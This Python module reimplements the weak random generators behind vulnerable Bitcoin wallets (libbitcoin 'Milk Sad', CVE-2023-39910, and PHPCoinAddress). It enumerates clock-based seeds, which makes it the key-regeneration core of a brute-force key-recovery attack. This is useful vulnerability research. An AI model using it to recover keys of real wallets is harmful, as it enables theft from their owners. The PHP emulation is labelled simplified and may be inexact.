"""Weak PRNG implementations used by vulnerable Bitcoin wallet software."""

from __future__ import annotations

import subprocess
from functools import lru_cache
from pathlib import Path
from typing import Iterator

_GEN_BIN = Path(__file__).resolve().parent / "weak_entropy_gen"


def ensure_gen_binary() -> None:
    if _GEN_BIN.exists():
        return
    import subprocess
    src = Path(__file__).resolve().parent / "weak_entropy_gen.cpp"
    subprocess.check_call(["g++", "-std=c++17", "-O2", str(src), "-o", str(_GEN_BIN)])


class StdMT19937:
    """C++11 std::mt19937 compatible Mersenne Twister (MT19937)."""

    N = 624
    M = 397
    MATRIX_A = 0x9908B0DF
    UPPER_MASK = 0x80000000
    LOWER_MASK = 0x7FFFFFFF

    def __init__(self, seed: int) -> None:
        self.mt = [0] * self.N
        self.index = self.N
        self.mt[0] = seed & 0xFFFFFFFF
        for i in range(1, self.N):
            self.mt[i] = (
                1812433253 * (self.mt[i - 1] ^ (self.mt[i - 1] >> 30)) + i
            ) & 0xFFFFFFFF

    def _twist(self) -> None:
        for i in range(self.N):
            y = (self.mt[i] & self.UPPER_MASK) | (self.mt[(i + 1) % self.N] & self.LOWER_MASK)
            self.mt[i] = self.mt[(i + self.M) % self.N] ^ (y >> 1) ^ (
                self.MATRIX_A if (y & 1) else 0
            )
        self.index = 0

    def _gen_int32(self) -> int:
        if self.index >= self.N:
            self._twist()
        y = self.mt[self.index]
        self.index += 1
        y ^= y >> 11
        y ^= (y << 7) & 0x9D2C5680
        y ^= (y << 15) & 0xEFC60000
        y ^= y >> 18
        return y & 0xFFFFFFFF

    def uniform_u16(self, lo: int, hi: int) -> int:
        """std::uniform_int_distribution<uint16_t>(lo, hi) via Lemire (libstdc++-compatible)."""
        span = hi - lo + 1
        while True:
            x = self._gen_int32()
            m = x * span
            l = m & 0xFFFFFFFF
            if l < span:
                t = (-span) & 0xFFFFFFFF
                if l < t:
                    continue
            return lo + (m >> 32)


def mt19937_bytes_pure(seed_u32: int, nbytes: int = 32, skip: int = 0) -> bytes:
    """In-process C++11 mt19937 + uniform_int_distribution<uint16_t>(0, 255)."""
    rng = StdMT19937(seed_u32 & 0xFFFFFFFF)
    for _ in range(skip):
        rng.uniform_u16(0, 255)
    return bytes(rng.uniform_u16(0, 255) for _ in range(nbytes))


@lru_cache(maxsize=4096)
def mt19937_stream(seed_u32: int, nbytes: int) -> bytes:
    """Prefer pure Python; fall back to C++ helper for cross-check builds."""
    try:
        return mt19937_bytes_pure(seed_u32, nbytes, 0)
    except Exception:
        ensure_gen_binary()
        out = subprocess.check_output(
            [str(_GEN_BIN), "--stream", str(nbytes), str(seed_u32)],
            text=True,
        ).strip()
        return bytes(int(x) for x in out.split(","))


def mt19937_bytes(seed_u32: int, nbytes: int = 32, skip: int = 0) -> bytes:
    """C++ std::mt19937 + uniform_int(0,255); skip = prior output rounds."""
    return mt19937_bytes_pure(seed_u32, nbytes, skip)


@lru_cache(maxsize=65536)
def libbitcoin_v36_entropy(seed_u32: int, nbytes: int = 32) -> bytes:
    """libbitcoin-explorer 3.x bx seed entropy (CVE-2023-39910 / Milk Sad)."""
    if nbytes != 32:
        raise ValueError("only 32-byte bx seed supported")
    return mt19937_bytes(seed_u32, 32, 0)


def libbitcoin_seed_from_nanoseconds(ns: int) -> int:
    """get_clock_seed() in libbitcoin-system v3.6.0."""
    return ns & 0xFFFFFFFF


def iter_libbitcoin_seeds(
    start_ns: int, end_ns: int, stride_ns: int
) -> Iterator[tuple[int, int]]:
    """Yield (nanoseconds, seed_u32) pairs for a wall-clock range."""
    ns = start_ns
    while ns < end_ns:
        yield ns, libbitcoin_seed_from_nanoseconds(ns)
        ns += stride_ns


def php_mt_rand_range(rng: StdMT19937, lo: int, hi: int) -> int:
    """PHP 7.1+ mt_rand(lo, hi) using MT19937 (simplified; no PHP global state)."""
    if lo > hi:
        lo, hi = hi, lo
    return rng.uniform_u16(lo, hi) if hi <= 0xFFFF else rng.uniform_u16(lo, min(hi, 0xFFFF))


def phpcoinaddress_privkey(seed_u32: int) -> bytes:
    """PHPCoinAddress create_key_pair() mt_rand loop (PHP 7.1 MT19937, per-seed)."""
    rng = StdMT19937(seed_u32)
    out = bytearray()
    for i in range(32):
        hi = 0xFE if i == 0 else 0xFF
        out.append(php_mt_rand_range(rng, 0, hi) & 0xFF)
    return bytes(out)


def verify_milksad_test_vector() -> bool:
    expected = bytes(
        [
            140, 151, 183, 216, 154, 219, 139, 216, 108, 159, 165, 98, 112, 76, 228,
            14, 246, 69, 98, 122, 202, 207, 135, 122, 145, 100, 236, 214, 18, 86, 22, 165,
        ]
    )
    return libbitcoin_v36_entropy(0) == expected
